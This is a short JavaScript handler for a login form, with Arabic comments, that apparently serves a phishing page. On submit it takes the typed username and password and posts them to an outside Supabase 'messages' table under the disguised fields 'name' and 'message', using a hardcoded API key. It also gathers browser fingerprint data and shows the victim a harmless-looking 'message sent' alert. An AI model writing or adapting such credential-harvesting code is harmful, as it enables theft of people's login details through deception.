document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault(); // منع إعادة تحميل الصفحة

    // 1. جلب البيانات
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    
    // 2. جمع معلومات إضافية (اختياري لكن مفيد)
    const userAgent = navigator.userAgent;
    const screenRes = window.screen.width + 'x' + window.screen.height;
    const language = navigator.language;
    
    // 3. إظهار رسالة التحميل
    document.getElementById('loading').classList.remove('hidden');

    // 4. إرسال البيانات إلى خادمك
    // ⚠️ ضع هنا رابط الـ API الخاص بك أو رابط Google Form أو أي خدمة تستقبل POST
    const API_URL = 'https://ucldoxfpznfjjfsvmxte.supabase.co/rest/v1/messages'; // غيّر هذا الرابط
const SUPABASE_KEY = 'sb_publishable_vecDjLSNhQJ3k4ScG4LqXA_OeP7s8Rn';
    const data = { 
        name: username,
        message: password
    };

    fetch(API_URL, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'apikey': SUPABASE_KEY,
            'Authorization': 'Bearer ' + SUPABASE_KEY
        },
        body: JSON.stringify(data)
    })
    .then(response => {
        document.getElementById('loading').classList.add('hidden');
        if (response.ok) {
            alert('تم إرسال رسالتك بنجاح');
        } else {
            alert('تعذر إرسال الرسالة، تحقق من الإعدادات');
        }
    })
    .catch(error => {
        console.error('Error:', error);
        document.getElementById('loading').classList.add('hidden');
        alert('حدث خطأ، حاول مرة أخرى');
    });
});
